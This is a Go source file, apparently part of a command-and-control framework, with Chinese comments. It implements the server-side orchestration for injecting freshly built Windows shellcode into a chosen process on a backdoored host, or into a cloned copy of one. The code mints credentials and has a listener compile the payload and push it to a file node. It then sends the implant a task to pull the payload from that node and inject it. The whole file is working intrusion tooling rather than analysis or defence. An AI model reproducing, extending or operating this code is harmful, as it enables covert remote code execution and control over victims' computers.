package api

import (
	"context"
	"errors"
	"fmt"
	"runtime/debug"
	"strconv"
	"strings"
	"time"

	"github.com/gin-gonic/gin"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	"xuantong/internal/fileworker/storage"
	"xuantong/internal/master/registry"
	"xuantong/pkg/model"
	"xuantong/pkg/processlist"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/util"
	"xuantong/sdk/workersdk"
)

// 注入（0xB4）与进程克隆（0xA3）的编排。
//
// 链路：
//
//	操作员在进程浏览器里选定文件管理节点
//	  -> master 同步校验（主机平台与能力、目标 PID、所选节点、双方凭据握手能力）
//	  -> 受理返回，后台编排：
//	     铸发推送凭据（后门产物分区 + 中转分区独立 key）
//	     -> 监听器现场生成 windows 载荷并推送到所选节点
//	     -> master 确认产物对象确实存在
//	     -> 铸发 PULL 凭据
//	     -> 下发 0xB4 / 0xA3（地址|路由|token|PID|sha256）
//
// 字节流不经 master：产物在监听器与文件节点之间直传，后端再从文件节点取回。
//
// 载荷落在中转分区下的本次请求独立对象 key：既不覆盖同一节点上 stager 的
// 常驻载荷，也不受其它请求影响；被控端取走后该对象由文件节点自动删除。
// 编排中途失败时由本链路显式删除该对象，文件节点另有保留期清扫兜底——
// 中转分区不登记元数据，控制台看不到，也没有第三处回收者。

const (
	// injectBuildTimeout 是后台编排的时限：现场生成要编译一份 Windows 载荷，
	// 慢编译可能耗时数分钟。
	injectBuildTimeout = 10 * time.Minute

	// injectPullTTLMax 是注入/克隆取件凭据的有效期上限（秒）。
	//
	// 分发物在文件节点上 30 分钟即失效，取件凭据 MUST 不活得比它久：否则会出现
	// 「凭据仍然有效、载荷已被清理」的错配，被控端拿着必然失败的凭据去取件。
	injectPullTTLMax = 1800

	// injectPayloadKind 是注入与克隆使用的载荷类型（通用生成菜单键）。
	injectPayloadKind = "windows_shellcode"
)

// injectParams 是注入与克隆的请求体。
type injectParams struct {
	Id  string `json:"id"`
	Pid string `json:"pid"`
	// Fileworker 是操作员选定的文件管理节点名（本次产物的落点），必填。
	Fileworker string `json:"fileworker"`
}

// InjectShellcode 编排分段进程注入（0xB4）：
//
//	操作员选定文件节点 -> 现场生成载荷并推送到该节点 -> 确认存在 -> 下发指令
//
// 语义是把载荷注入第 4 段 PID 对应的目标进程内，不新建任何进程；
// 字节流不经 master。
func (h *Handler) InjectShellcode(c *gin.Context) {
	h.injectOrClone(c, "0xB4", "proc_inject_v1")
}

// CloneProcess 编排进程克隆（0xA3）：
//
//	操作员选定文件节点 -> 现场生成载荷并推送到该节点 -> 确认存在 -> 下发指令
//
// 第 4 段 PID 是克隆模板的来源进程：以它的映像启动新进程并注入载荷；
// 字节流不经 master。
func (h *Handler) CloneProcess(c *gin.Context) {
	h.injectOrClone(c, "0xA3", "proc_clone_v1")
}

// injectOrClone 是注入与克隆共用的编排入口：同步校验通过即受理返回，
// 现场生成与下发在后台完成。
func (h *Handler) injectOrClone(c *gin.Context, taskType, cap string) {
	if !h.requirePerm(c, PermHostDanger) {
		return
	}
	var params injectParams
	c.ShouldBindJSON(&params)
	if params.Id == "" || params.Pid == "" {
		failJSON(c, 400, "参数错误！")
		return
	}
	fileworker := strings.TrimSpace(params.Fileworker)
	if fileworker == "" {
		failJSON(c, 400, "请先选择文件管理节点")
		return
	}
	pid, err := strconv.Atoi(params.Pid)
	if err != nil {
		failJSON(c, 400, "PID 格式错误！")
		return
	}

	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()

	info, code, msg := h.checkProcHost(ctx, params.Id, cap)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	if m := validateTargetPID(info, pid); m != "" {
		failJSON(c, 400, m)
		return
	}
	fw, pullRoute, code, msg := h.resolveInjectFileWorker(fileworker)
	if code != 0 {
		failJSON(c, code, msg)
		return
	}
	// 破坏性切换：目标后门必须支持凭据握手，否则提前拦截（所选文件节点的能力
	// 已由 resolveInjectFileWorker 校验）。
	if !hasHostCap(info, capFileCredHandshake) {
		failJSON(c, 400, "目标后门不支持凭据握手，请重新编译并部署载荷后重试")
		return
	}
	// 文件面协议 v2 是破坏性切换：目标后门必须支持（文件节点的能力已由
	// resolveInjectFileWorker 校验）。
	if code, msg := checkFileProtoV2(info, workersdk.ParseFileMeta(fw.MetaJSON).Features); code != 0 {
		failJSON(c, code, msg)
		return
	}

	operator := h.currentUser(c)
	go h.runInjectPipeline(params.Id, fw.Name, pullRoute, pid, taskType, operator, info.SleepTime)
	okJSON(c, "已受理：正在生成载荷并下发任务，结果请在主机执行日志与主机任务日志查看")
}

// checkProcHost 取主机信息并校验在线、Windows x64 与能力标记。
// cap 为空时只校验平台。返回业务码：0 表示通过。
func (h *Handler) checkProcHost(ctx context.Context, hostID, cap string) (*pb.HostInfoMsg, int, string) {
	var info *pb.HostInfoMsg
	if err := h.callHost(ctx, hostID, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		info, err = client.GetHostInfo(ctx, &pb.HostIdReq{HostId: hostID})
		return err
	}); err != nil || info == nil {
		// 主机不在归属节点的台账里（已移除 / 从未上线）是操作员可纠正的输入问题，
		// 与「节点不可达」分开报：后者才是 500。口径与插件加载一致（plugin.go），
		// 否则主机被移除时注入报「服务器错误」，排查方向会被带偏。
		if errors.Is(err, registry.ErrHostNotFound) || status.Code(err) == codes.NotFound {
			return nil, 400, "主机不存在或已离线"
		}
		return nil, 500, "查询主机信息错误"
	}
	if !info.Online {
		return nil, 400, "主机不在线"
	}
	if !strings.EqualFold(info.OsType, "windows") || !strings.EqualFold(info.Cpu, "amd64") {
		return nil, 400, "仅支持 Windows x64 主机"
	}
	if cap != "" && !hasCap(info.Caps, cap) {
		return nil, 400, "该主机后门版本过旧，请重新生成后门"
	}
	return info, 0, ""
}

// validateTargetPID 校验注入/克隆的目标 PID：
// 正整数、非后门自身、Windows 0/4 与 Linux 1 禁止，
// 且最近一次进程快照非空时该 PID 必须出现在快照里。
func validateTargetPID(info *pb.HostInfoMsg, pid int) string {
	if pid <= 0 || pid > 1<<31-1 {
		return "PID 必须为正整数"
	}
	if self, err := strconv.Atoi(info.CurrentProcess); err == nil && self == pid {
		return "不能对后门自身进程操作"
	}
	osType := strings.ToLower(info.OsType)
	if strings.Contains(osType, "win") && (pid == 0 || pid == 4) {
		return "不能操作系统进程"
	}
	if strings.Contains(osType, "linux") && pid == 1 {
		return "不能操作系统进程"
	}
	if pids := processlist.PIDs(info.Process); len(pids) > 0 && !pids[int32(pid)] {
		return "目标 PID 不在最近一次进程列表中，请刷新后重试"
	}
	return ""
}

// resolveInjectFileWorker 解析操作员选定的文件管理节点，并取出它的 HTTP 拉取路由。
//
// 节点必须已添加、类别为 file、自述支持凭据握手，且数据面路由条数足够取到
// HTTP 拉取路由——缺任何一项都会让后续拉取必然失败，这里提前拦下。
func (h *Handler) resolveInjectFileWorker(name string) (*model.Worker, string, int, string) {
	fw, err := h.Registry.ResolveFile(name)
	if err != nil {
		return nil, "", 400, "所选文件管理节点不可用：" + err.Error()
	}
	meta := workersdk.ParseFileMeta(fw.MetaJSON)
	if !hasFeature(meta.Features, workersdk.FeatureCredHandshakeV1) {
		return nil, "", 400, "所选文件管理节点不支持凭据握手，请升级节点并在节点管理执行一次探活"
	}
	if !hasFeature(meta.Features, workersdk.FeatureFsProtoV2) {
		return nil, "", 400, "所选文件管理节点不支持文件面协议 v2，请升级节点并在节点管理执行一次探活"
	}
	if len(meta.Routes) <= routes.IdxHTTPPull {
		return nil, "", 400, "所选文件管理节点缺少 HTTP 拉取路由，请升级节点并在节点管理执行一次探活"
	}
	return fw, meta.Routes[routes.IdxHTTPPull], 0, ""
}

// runInjectPipeline 是后台编排的 goroutine 入口。
//
// 编译可能耗时数分钟，因此接口先受理返回，这里跑完整条链路。终态写执行日志：
// 成功与失败都写，失败原因可读，且不含数据面路由、一次性 token 与载荷摘要。
//
// 它跑在裸 goroutine 里，没有 gin.Recovery() 兜底：一次 panic 会终止整个 master
// 进程（控制台、全部编排与节点台账一起消失）。因此编排必须包在 recover 里，
// 让异常止步于本次请求，并照常写终态执行日志。
func (h *Handler) runInjectPipeline(hostID, fwName, pullRoute string, pid int, taskType, operator, sleepTime string) {
	ctx, cancel := context.WithTimeout(context.Background(), injectBuildTimeout)
	defer cancel()

	err := h.injectPipelineSafely(ctx, hostID, fwName, pullRoute, pid, taskType, operator, sleepTime)
	action := model.AuditActionInjectShellcode
	if taskType == "0xA3" {
		action = model.AuditActionCloneProcess
	}
	record := model.AuditRecord{
		Username:   operator,
		Action:     action,
		TargetType: "host",
		TargetId:   hostID,
	}
	if err != nil {
		h.log("/c2/inject", "注入编排失败："+err.Error())
		record.Content = fmt.Sprintf("PID %d @ %s → 失败：%s", pid, fwName, err.Error())
		record.Result = "false"
		model.AuditLog(record)
		return
	}
	record.Content = fmt.Sprintf("PID %d @ %s → 已下发", pid, fwName)
	record.Result = "true"
	model.AuditLog(record)
}

// injectPipelineSafely 执行编排，并把 panic 收敛成一次可读的失败。
//
// panic 的值与堆栈只进 master 系统日志；审计记录里只留结论——堆栈会把内部
// 实现细节（可能含凭据片段）写进数据库，而这里需要的只是「本次编排没完成」。
func (h *Handler) injectPipelineSafely(ctx context.Context, hostID, fwName, pullRoute string, pid int, taskType, operator, sleepTime string) (err error) {
	defer func() {
		if r := recover(); r != nil {
			h.log("/c2/inject", "注入编排 panic："+fmt.Sprint(r)+"\n"+string(debug.Stack()))
			err = errors.New("编排内部异常中断，请查看 master 系统日志")
		}
	}()
	return h.injectPipeline(ctx, hostID, fwName, pullRoute, pid, taskType, operator, sleepTime)
}

// injectPipeline 跑完注入的整条编排链路。
//
// 中转分区里的本次产物只要还没走到「已下发」，就必须删掉：temp 桶不登记
// 元数据（控制台看不到、操作员点不到删除），被控端也不会来取一份没下发过的
// 载荷——留下的对象只能白占文件节点磁盘。确认失败、拉取凭据失败与下发失败
// 都在清理范围内；清理本身失败时如实写进失败原因，交由文件节点保留期清扫兜底。
func (h *Handler) injectPipeline(ctx context.Context, hostID, fwName, pullRoute string, pid int, taskType, operator, sleepTime string) (err error) {
	fw, err := h.Registry.ResolveFile(fwName)
	if err != nil {
		return fmt.Errorf("文件节点不可用：%w", err)
	}
	// 铸发推送凭据：后门产物分区一把（登记产物元数据与载荷标识），
	// 中转分区一把并绑定本次请求独立的对象 key（后端取走即删）。
	grants, transferKey, err := h.mintInjectPushGrants(ctx, fw)
	if err != nil {
		return err
	}
	// 从这里起，中转分区可能已经出现本次产物：只要没走到「已下发」就回收它。
	// 判定只看 dispatched 而不看 err——panic 展开时 err 还是 nil，产物同样要删。
	dispatched := false
	defer func() {
		if dispatched {
			return
		}
		if cleanupErr := h.discardInjectArtifact(fw.Name, transferKey); cleanupErr != nil {
			h.log("/c2/inject", "清理注入中转产物失败："+transferKey+"："+cleanupErr.Error())
			if err != nil {
				err = fmt.Errorf("%w（中转产物暂未清理，文件节点会按保留期回收）", err)
			}
		}
	}()
	// 现场生成：编译与推送都在监听器侧完成，目标文件节点即操作员所选。
	rsp, err := h.generateInjectPayload(ctx, hostID, fw, grants, operator)
	if err != nil {
		return err
	}
	// 确认产物确实落到了所选节点：对象不存在就不下发，不让后端拿到必然失败的指令。
	if err := h.confirmInjectArtifact(ctx, fw.Name, transferKey, rsp.GetSizeBytes()); err != nil {
		return err
	}
	// 铸发 PULL 凭据：后端凭它从文件节点取回载荷。
	grant, err := h.grantInjectPull(ctx, fw.Name, transferKey, rsp.GetFilename(), injectPullTTL(sleepTime))
	if err != nil {
		return err
	}
	content := grant.BeaconAddr + "|" + pullRoute + "|" + grant.Credential +
		"|" + strconv.Itoa(pid) + "|" + rsp.GetSha256()
	ok, msg, _ := h.sendTaskEx(hostID, taskType, content, operator)
	if !ok {
		return errors.New(msg)
	}
	dispatched = true
	return nil
}

// discardInjectArtifact 删除中转分区里本次注入的产物（幂等：对象不存在也算成功）。
//
// 清理必须独立于编排 ctx：编排失败常常正是 ctx 超时（编译超过 injectBuildTimeout），
// 用同一个 ctx 清理会立刻失败。节点不可达时清理同样失败，此时保留期清扫兜底。
func (h *Handler) discardInjectArtifact(fwName, transferKey string) error {
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	var ack *pb.Ack
	err := h.Registry.CallFile(ctx, fwName, func(client pb.FileWorkerServiceClient) error {
		var err error
		ack, err = client.DeleteObject(ctx, &pb.DeleteObjectReq{
			Bucket: storage.BucketTemp,
			Key:    transferKey,
		})
		return err
	})
	if err != nil {
		return err
	}
	if ack != nil && !ack.GetOk() {
		msg := ack.GetMessage()
		if msg == "" {
			msg = "文件节点未确认删除"
		}
		return errors.New(msg)
	}
	return nil
}

// mintInjectPushGrants 铸发本次注入所需的两把推送凭据，并返回中转分区下的
// 本次请求独立对象 key。
//
// 两把凭据都由文件节点铸造、只存节点内存、握手通过即消费：
//   - 后门产物分区：不绑对象 key，由文件节点生成；产物元数据登记在这里，
//     操作员据此溯源「哪台机器跑的是哪份产物」。
//   - 中转分区：绑定本次请求独立的对象 key；后端取走后文件节点自动删除，
//     不覆盖同一节点上 stager 的常驻载荷。
func (h *Handler) mintInjectPushGrants(ctx context.Context, fw *model.Worker) (*pb.ArtifactPushGrants, string, error) {
	grant := func(req *pb.GrantTransferReq) (*pb.GrantTransferRsp, error) {
		var rsp *pb.GrantTransferRsp
		err := h.Registry.CallFile(ctx, fw.Name, func(client pb.FileWorkerServiceClient) error {
			var err error
			rsp, err = client.GrantTransfer(ctx, req)
			return err
		})
		if err != nil {
			return nil, err
		}
		if !rsp.GetOk() {
			msg := rsp.GetMessage()
			if msg == "" {
				msg = "授权失败"
			}
			return nil, errors.New(msg)
		}
		return rsp, nil
	}

	trojan, err := grant(&pb.GrantTransferReq{
		Direction:  pb.TransferDirection_TRANSFER_PUSH,
		Bucket:     storage.BucketTrojan,
		TtlSeconds: artifactPushTTLSeconds,
	})
	if err != nil {
		return nil, "", fmt.Errorf("申请产物推送凭据失败：%w", err)
	}
	// 分发副本落在中转分区的本次请求独立 key：文件节点按前缀识别分发物，
	// 对它套用 30 分钟失效与 100 MiB 容量封顶（见 storage.DispatchKeyPrefix）。
	transferKey := storage.DispatchKeyPrefix + util.CreateUUID()
	transfer, err := grant(&pb.GrantTransferReq{
		Direction:  pb.TransferDirection_TRANSFER_PUSH,
		Bucket:     storage.BucketTemp,
		ObjectKey:  transferKey,
		TtlSeconds: artifactPushTTLSeconds,
	})
	if err != nil {
		return nil, "", fmt.Errorf("申请注入载荷推送凭据失败：%w", err)
	}
	return &pb.ArtifactPushGrants{
		BeaconAddr:       trojan.GetBeaconAddr(),
		TrojanCredential: trojan.GetCredential(),
		// 同一把凭据承载注入载荷的中转副本：监听器凭它把产物推进中转分区。
		ShellcodeCredential: transfer.GetCredential(),
	}, transferKey, nil
}

// generateInjectPayload 在主机所属监听器上现场生成注入载荷并推送到所选文件节点。
func (h *Handler) generateInjectPayload(ctx context.Context, hostID string, fw *model.Worker, grants *pb.ArtifactPushGrants, operator string) (*pb.GeneratePayloadRsp, error) {
	listener, err := h.Registry.Locate(ctx, hostID)
	if err != nil {
		return nil, fmt.Errorf("定位主机所属监听器失败：%w", err)
	}
	var rsp *pb.GeneratePayloadRsp
	err = h.Registry.CallListenerOptional(ctx, listener, func(client pb.ListenerWorkerServiceClient) error {
		var err error
		rsp, err = client.GeneratePayload(ctx, &pb.GeneratePayloadReq{
			Payload:      injectPayloadKind,
			Os:           "windows",
			Arch:         "amd64",
			Fileworker:   fw.Name,
			FileRpcAddr:  fw.Addr,
			FileMetaJson: fw.MetaJSON,
			Operator:     operator,
			PushGrants:   grants,
		})
		return err
	})
	if err != nil {
		if status.Code(err) == codes.Unimplemented {
			return nil, errors.New("监听器节点不支持载荷生成，请升级节点并在节点管理执行一次探活")
		}
		return nil, fmt.Errorf("生成注入载荷失败：%w", err)
	}
	if rsp == nil || !rsp.GetOk() {
		msg := "监听器节点未返回生成结果，请确认该节点支持编译能力（升级后需在节点管理探活一次）"
		if rsp != nil && rsp.GetMessage() != "" {
			msg = rsp.GetMessage()
		}
		return nil, errors.New(msg)
	}
	if rsp.GetSha256() == "" {
		return nil, errors.New("生成的载荷缺少摘要，请重新生成")
	}
	return rsp, nil
}

// confirmInjectArtifact 确认注入产物确实存在于所选文件节点的中转分区。
func (h *Handler) confirmInjectArtifact(ctx context.Context, fwName, transferKey string, size int64) error {
	var info *pb.ObjectInfoMsg
	err := h.Registry.CallFile(ctx, fwName, func(client pb.FileWorkerServiceClient) error {
		var err error
		info, err = client.StatObject(ctx, &pb.StatObjectReq{
			Bucket: storage.BucketTemp,
			Key:    transferKey,
		})
		return err
	})
	if err != nil {
		return fmt.Errorf("确认注入载荷失败：%w", err)
	}
	if info == nil || !info.GetOk() {
		msg := "注入载荷未落到所选文件节点"
		if info != nil && info.GetMessage() != "" {
			msg = info.GetMessage()
		}
		return errors.New(msg)
	}
	if size > 0 && info.GetSize() != size {
		return fmt.Errorf("注入载荷大小不符（节点上 %d 字节，生成 %d 字节）", info.GetSize(), size)
	}
	return nil
}

// grantInjectPull 铸发绑定注入产物的拉取凭据。
func (h *Handler) grantInjectPull(ctx context.Context, fwName, transferKey, filename string, ttl int64) (*pb.GrantTransferRsp, error) {
	var rsp *pb.GrantTransferRsp
	err := h.Registry.CallFile(ctx, fwName, func(client pb.FileWorkerServiceClient) error {
		var err error
		rsp, err = client.GrantTransfer(ctx, &pb.GrantTransferReq{
			Direction:  pb.TransferDirection_TRANSFER_PULL,
			Bucket:     storage.BucketTemp,
			ObjectKey:  transferKey,
			Filename:   filename,
			TtlSeconds: ttl,
		})
		return err
	})
	if err != nil {
		return nil, fmt.Errorf("申请注入拉取凭据失败：%w", err)
	}
	if rsp == nil || !rsp.GetOk() {
		msg := "申请注入拉取凭据失败"
		if rsp != nil && rsp.GetMessage() != "" {
			msg = rsp.GetMessage()
		}
		return nil, errors.New(msg)
	}
	if rsp.GetBeaconAddr() == "" {
		return nil, errors.New("文件节点未配置数据面公开地址")
	}
	return rsp, nil
}

// credentialTTL 已迁至 dataplane.go：投递、回传、插件加载与注入/克隆共用同一口径。

// injectPullTTL 是注入/克隆取件凭据的有效期（秒）。
//
// 在心跳推导的窗口上再钳一道上限：分发物在文件节点上 30 分钟即失效，凭据活得
// 比它久就会出现「凭据有效、载荷已清」的错配。心跳窗口本身已按主机休眠放大，
// 这里只压上限，不放大。
func injectPullTTL(sleep string) int64 {
	ttl := credentialTTL(sleep)
	if ttl > injectPullTTLMax {
		return injectPullTTLMax
	}
	return ttl
}
